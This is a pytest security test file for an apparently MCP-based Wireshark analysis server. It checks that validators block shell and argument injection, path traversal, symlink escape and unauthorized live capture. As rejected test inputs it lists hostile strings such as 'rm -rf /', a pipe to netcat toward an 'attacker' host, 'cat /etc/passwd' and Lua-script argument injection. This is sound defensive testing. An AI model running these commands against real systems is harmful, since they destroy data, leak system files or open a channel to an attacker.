"""Security tests for injection guards, path traversal, symlink escape, and access control."""

from __future__ import annotations

import os
import sys
from pathlib import Path

import pytest

from mcp_wireshark_enterprise.capture.live_capture import (
    validate_capture_filter as validate_live_capture_filter,
)
from mcp_wireshark_enterprise.config import Settings
from mcp_wireshark_enterprise.security import (
    AccessController,
    AuditLogger,
    is_path_within_directory,
    validate_capture_filter,
    validate_display_filter,
    validate_domain,
    validate_executable_path,
    validate_interface_id,
    validate_ioc,
    validate_ip_address,
    validate_limit_offset,
    validate_mac_address,
    validate_output_path,
    validate_packet_numbers,
    validate_pcap_input_path,
    validate_tshark_args,
    validate_tshark_fields,
    validate_uuid,
)
from mcp_wireshark_enterprise.services.analysis_service import AnalysisService
from mcp_wireshark_enterprise.utils.exceptions import (
    AccessControlError,
    CaptureDisabledError,
    FilterValidationError,
    PathSecurityError,
    ValidationError,
)


@pytest.mark.parametrize(
    "payload",
    [
        "ip.addr == 1.2.3.4; rm -rf /",
        "tcp && calc.exe",
        "dns || whoami",
        "http`id`",
        "tcp $(whoami)",
        "ip.src == 1.1.1.1 > /tmp/out",
        "tcp | nc attacker 4444",
        "tcp\n-X lua_script:evil.lua",
        "tcp\x00",
    ],
)
def test_shell_injection_blocked_in_filters(payload: str) -> None:
    """Display and capture filter validators block shell metacharacters and control chars."""
    with pytest.raises(FilterValidationError):
        validate_display_filter(payload)
    with pytest.raises(FilterValidationError):
        validate_capture_filter(payload)
    with pytest.raises(FilterValidationError):
        validate_live_capture_filter(payload)


@pytest.mark.parametrize(
    "bad_iface",
    [
        "eth0; id",
        "eth0 && calc",
        "eth0 | cat /etc/passwd",
        "eth0`id`",
        "eth0$(whoami)",
        "-i",
        "-X",
        "eth0\x00",
        "../eth0",
    ],
)
def test_shell_and_argument_injection_blocked_in_interface_ids(bad_iface: str) -> None:
    """Interface validator rejects shell metacharacters, leading '-', null bytes, and traversal."""
    with pytest.raises(ValidationError):
        validate_interface_id(bad_iface)


@pytest.mark.parametrize(
    "bad_field",
    [
        "-e",
        "-X",
        ".ip.src",
        "ip..src",
        "ip.src;whoami",
        "ip.src$(id)",
        "IP.SRC",
    ],
)
def test_tshark_fields_reject_injection_and_invalid_names(bad_field: str) -> None:
    """TShark -e field validator blocks leading '-', traversal, and non-field characters."""
    with pytest.raises(ValidationError):
        validate_tshark_fields([bad_field])


@pytest.mark.parametrize(
    "bad_args",
    [
        ["-X", "lua_script:evil.lua"],
        ["-Xlua_script:evil.lua"],
        ["-o", "gui.window_title:pwn"],
        ["-C", "evil_profile"],
        ["--lua-script=evil.lua"],
        ["--pref=tcp.desegment_tcp_streams:false"],
        ["--config-profile=evil"],
        ["--export-objects", "http,/tmp"],
        ["-Y", "-X"],
        ["-f", "-o"],
        ["-e", "-C"],
        ["-r", "-bad.pcap"],
        ["-Y"],
        ["-r", "a.pcap\x00"],
    ],
)
def test_argument_injection_blocked_in_tshark_args(bad_args: list[str]) -> None:
    """validate_tshark_args blocks -X/-o/-C/--lua-script/--pref and leading '-' operands."""
    with pytest.raises(ValidationError):
        validate_tshark_args(bad_args)


def test_argument_injection_blocked_in_filters_and_output_filenames(
    test_settings: Settings,
) -> None:
    """Leading '-' is blocked in display filters, capture filters, domains, and output filenames."""
    with pytest.raises(FilterValidationError):
        validate_display_filter("-X lua_script:evil.lua")
    with pytest.raises(FilterValidationError):
        validate_capture_filter("-f evil")
    with pytest.raises(ValidationError):
        validate_domain("-evil.example.com")
    with pytest.raises(PathSecurityError):
        validate_output_path("-flag.json", test_settings)


@pytest.mark.parametrize(
    "traversal_path",
    [
        "../outside.pcap",
        "..\\outside.pcap",
        "sub/../../outside.pcap",
        "sub\\..\\..\\outside.pcap",
        "a/../b/../../outside.pcap",
        "normal.pcap\x00.txt",
        "normal\n.pcap",
        "   ",
    ],
)
def test_path_traversal_blocked_on_pcap_and_output_paths(
    traversal_path: str, test_settings: Settings
) -> None:
    """Path traversal ('../', '..\\', mixed) and control chars are rejected."""
    with pytest.raises(PathSecurityError):
        validate_pcap_input_path(traversal_path, test_settings)
    with pytest.raises(PathSecurityError):
        validate_output_path(traversal_path, test_settings)


def test_paths_outside_allowed_directories_blocked(
    test_settings: Settings,
    outside_dir: Path,
) -> None:
    """Files outside PCAP_ALLOWED_DIRECTORIES and OUTPUT_ALLOWED_DIRECTORY are denied."""
    outside_pcap = outside_dir / "outside.pcap"
    outside_pcap.write_bytes(b"\xd4\xc3\xb2\xa1" + b"\x00" * 24)

    with pytest.raises(PathSecurityError, match="outside configured allowed directories"):
        validate_pcap_input_path(outside_pcap, test_settings)

    with pytest.raises(PathSecurityError, match="outside allowed output directory"):
        validate_output_path(outside_dir / "leak.json", test_settings)

    with pytest.raises(PathSecurityError, match="reserved OS device name"):
        validate_output_path("CON.json", test_settings)

    with pytest.raises(PathSecurityError, match="extension"):
        validate_output_path("script.py", test_settings)

    assert is_path_within_directory(outside_pcap, outside_dir) is True


def test_symlink_escape_os_or_mocked(
    allowed_pcap_dir: Path,
    outside_dir: Path,
    output_dir: Path,
    test_settings: Settings,
) -> None:
    """Symlink escaping allowed directories is rejected (with Windows privilege graceful skip)."""
    outside_pcap = outside_dir / "secret.pcap"
    outside_pcap.write_bytes(b"\xd4\xc3\xb2\xa1" + b"\x00" * 24)
    link_path = allowed_pcap_dir / "escape.pcap"

    try:
        link_path.symlink_to(outside_pcap)
    except (OSError, NotImplementedError) as exc:
        pytest.skip(f"OS does not permit unprivileged symlink creation: {exc}")

    with pytest.raises(PathSecurityError, match=r"outside|Symbolic link|escapes"):
        validate_pcap_input_path(link_path, test_settings)

    out_link = output_dir / "out_escape.json"
    try:
        out_link.symlink_to(outside_dir / "target.json")
    except (OSError, NotImplementedError) as exc:
        pytest.skip(f"OS does not permit unprivileged file symlink creation: {exc}")

    with pytest.raises(PathSecurityError, match=r"Symlink targets are not permitted|Symbolic link"):
        validate_output_path(out_link, test_settings, overwrite=True)


def test_symlink_escape_logic_mocked_cross_platform(
    allowed_pcap_dir: Path,
    outside_dir: Path,
    output_dir: Path,
    test_settings: Settings,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Mocked symlink resolution guarantees symlink escape branches are covered on Windows/Linux."""
    candidate_in = allowed_pcap_dir / "mock_link.pcap"
    candidate_in.write_bytes(b"\xd4\xc3\xb2\xa1" + b"\x00" * 24)
    escaped_target = outside_dir / "outside_secret.pcap"

    orig_is_symlink = Path.is_symlink
    orig_resolve = Path.resolve

    def _fake_is_symlink(self: Path) -> bool:
        if self == candidate_in:
            return True
        return orig_is_symlink(self)

    def _fake_resolve(self: Path, strict: bool = False) -> Path:
        if self == candidate_in:
            return escaped_target
        return orig_resolve(self, strict=strict)

    monkeypatch.setattr(Path, "is_symlink", _fake_is_symlink)
    monkeypatch.setattr(Path, "resolve", _fake_resolve)

    with pytest.raises(PathSecurityError, match="Symbolic link outside allowed directories"):
        validate_pcap_input_path(candidate_in, test_settings)

    out_candidate = output_dir / "leaf_link.json"
    monkeypatch.setattr(
        Path,
        "is_symlink",
        lambda self: True if self == out_candidate else orig_is_symlink(self),
    )
    with pytest.raises(PathSecurityError, match="Symlink targets are not permitted"):
        validate_output_path(out_candidate, test_settings)


@pytest.mark.parametrize(
    "bpf_invalid",
    [
        "ip.src == 192.168.10.1",
        "http.request",
        "dns.qry.name",
        "tcp.port == 80",
        'http.host contains "example"',
        'tls.handshake.extensions_server_name matches "corp"',
        "tcp port 80 and (host 10.0.0.1",
        "tcp port 80)",
        'host "unclosed',
    ],
)
def test_display_vs_capture_filter_and_delimiter_checks(bpf_invalid: str) -> None:
    """BPF capture filter rejects display-filter syntax and unbalanced delimiters."""
    with pytest.raises(FilterValidationError):
        validate_capture_filter(bpf_invalid)
    with pytest.raises(FilterValidationError):
        validate_live_capture_filter(bpf_invalid)

    with pytest.raises(FilterValidationError):
        validate_capture_filter("()")
    with pytest.raises(FilterValidationError):
        validate_capture_filter('host "abc\\')
    with pytest.raises(FilterValidationError):
        validate_display_filter("()")
    with pytest.raises(FilterValidationError):
        validate_display_filter("tcp and [1:2")
    with pytest.raises(FilterValidationError):
        validate_display_filter("tcp and ]")
    with pytest.raises(FilterValidationError):
        validate_display_filter("x" * 2000)

    assert validate_capture_filter("tcp port 443 and host 192.168.10.1") == (
        "tcp port 443 and host 192.168.10.1"
    )
    assert validate_display_filter("ip.src == 192.168.10.1 and tcp.dstport == 443") == (
        "ip.src == 192.168.10.1 and tcp.dstport == 443"
    )


def test_misc_validators_and_executable_validation(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Validate IP, domain, MAC, IOC, pagination, UUID, and executable path checks."""
    assert validate_ip_address("192.168.10.10") == "192.168.10.10"
    assert validate_ip_address("2001:db8::1") == "2001:db8::1"
    for bad_ip in ("", "not-an-ip", "192.168.10.0/24", "fe80::1%eth0", 123):
        with pytest.raises(ValidationError):
            validate_ip_address(bad_ip)  # type: ignore[arg-type]

    assert validate_domain("Sub.Example.COM.") == "sub.example.com"
    for bad_dom in (
        "-bad.example.com",
        "http://example.com",
        "192.168.1.1",
        "bad..example.com",
        "bad!label.com",
        "host.123",
    ):
        with pytest.raises(ValidationError):
            validate_domain(bad_dom)

    assert validate_mac_address("aa-bb-cc-dd-ee-ff") == "aa:bb:cc:dd:ee:ff"
    assert validate_mac_address("aabb.ccdd.eeff") == "aa:bb:cc:dd:ee:ff"
    with pytest.raises(ValidationError):
        validate_mac_address("not-a-mac")

    assert validate_ioc("192.168.10.0/24")[0] == "cidr"
    assert validate_ioc("192.168.10.0/24", "cidr")[0] == "cidr"
    assert validate_ioc("a" * 64)[0] == "hash"
    assert validate_ioc("a" * 64, "hash")[0] == "hash"
    assert validate_ioc("192.168.10.1", "ipv4")[0] == "ipv4"
    assert validate_ioc("aa:bb:cc:dd:ee:ff", "mac")[0] == "mac"
    assert validate_ioc("example.com", "domain")[0] == "domain"
    for bad_ioc in (
        ("192.168.1.1", "ipv6"),
        ("bad-hash", "hash"),
        ("bad-cidr", "cidr"),
        ("val", "unsupported"),
    ):
        with pytest.raises(ValidationError):
            validate_ioc(*bad_ioc)

    assert validate_packet_numbers([3, 1, 3, 2]) == [3, 1, 2]
    for bad_pkts in ("1,2", [], [0], [True], list(range(1, 1005))):
        with pytest.raises(ValidationError):
            validate_packet_numbers(bad_pkts)  # type: ignore[arg-type]

    assert validate_limit_offset(50, 10) == (50, 10)
    for bad_lim in ((0, 0), (6000, 0), (10, -1), (True, 0), (10, False)):
        with pytest.raises(ValidationError):
            validate_limit_offset(*bad_lim)  # type: ignore[arg-type]

    assert validate_uuid("550E8400-E29B-41D4-A716-446655440000") == (
        "550e8400-e29b-41d4-a716-446655440000"
    )
    with pytest.raises(ValidationError):
        validate_uuid("not-a-uuid")

    assert validate_tshark_fields(["frame.number", "frame.number", "ip.src"]) == [
        "frame.number",
        "ip.src",
    ]
    with pytest.raises(ValidationError):
        validate_tshark_fields("ip.src")  # type: ignore[arg-type]
    with pytest.raises(ValidationError):
        validate_tshark_fields([])
    with pytest.raises(ValidationError):
        validate_tshark_fields([f"f.{i}" for i in range(70)])

    assert validate_tshark_args(["-r", "capture.pcap", "-T", "json"]) == [
        "-r",
        "capture.pcap",
        "-T",
        "json",
    ]
    for bad_tshark_args in ("-v", [], ["-v", 123], ["-Y", "   "]):
        with pytest.raises(ValidationError):
            validate_tshark_args(bad_tshark_args)  # type: ignore[arg-type]

    assert validate_executable_path(sys.executable) == Path(sys.executable).resolve()
    for bad_exe in (123, "   ", "exe\x00", "../tshark", tmp_path, tmp_path / "does_not_exist.exe"):
        with pytest.raises(ValidationError):
            validate_executable_path(bad_exe)  # type: ignore[arg-type]

    # Non-Windows executable bit check branch (without mutating global os.name)
    from types import SimpleNamespace

    fake_exe = tmp_path / "nonexec_tshark"
    fake_exe.write_text("#!/bin/sh\n", encoding="utf-8")
    monkeypatch.setattr(
        "mcp_wireshark_enterprise.security.process_security.os",
        SimpleNamespace(name="posix", X_OK=os.X_OK, access=lambda _p, _m: False),
    )
    with pytest.raises(ValidationError, match="not marked executable"):
        validate_executable_path(fake_exe)


def test_access_controller_read_only_and_live_capture_guards(
    populate_fixtures: dict[str, Path],
    test_settings: Settings,
    live_capture_settings: Settings,
) -> None:
    """AccessController blocks PCAP writes, disabled live capture, and unauthorized interfaces."""
    audit = AuditLogger()
    ctrl_disabled = AccessController(settings=test_settings, audit_logger=audit)

    pcap = populate_fixtures["normal_traffic.pcap"]
    assert ctrl_disabled.authorize_pcap_read(pcap, operation="analyze") == pcap.resolve()

    for forbidden_op in ("write", "delete", "modify", "overwrite"):
        with pytest.raises(AccessControlError, match="read-only policy"):
            ctrl_disabled.authorize_pcap_read(pcap, operation=forbidden_op)

    with pytest.raises(CaptureDisabledError):
        ctrl_disabled.require_live_capture_authorized("eth0", explicit_authorization=True)

    svc_disabled = AnalysisService(settings=test_settings)
    disabled_resp = svc_disabled.start_live_capture("eth0", authorized=True)
    assert disabled_resp.success is False
    assert isinstance(disabled_resp.error, dict)
    assert disabled_resp.error["code"] == "CAPTURE_DISABLED"

    ctrl_enabled = AccessController(settings=live_capture_settings, audit_logger=audit)
    assert ctrl_enabled.require_live_capture_authorized("eth0", explicit_authorization=True) == (
        "eth0"
    )
    with pytest.raises(AccessControlError):
        ctrl_enabled.require_live_capture_authorized("eth0", explicit_authorization=False)
    with pytest.raises(AccessControlError):
        ctrl_enabled.require_live_capture_authorized("wlan9", explicit_authorization=True)

    # AuditLogger omits forbidden raw payload keys
    recorded = audit.log_analysis_executed(
        "analyze_http",
        details={"raw_payload": "deadbeef", "Authorization": "Bearer leak999"},
    )
    assert recorded["details"]["raw_payload"] == "[OMITTED_PAYLOAD]"
    assert recorded["details"]["Authorization"] == "[REDACTED]"
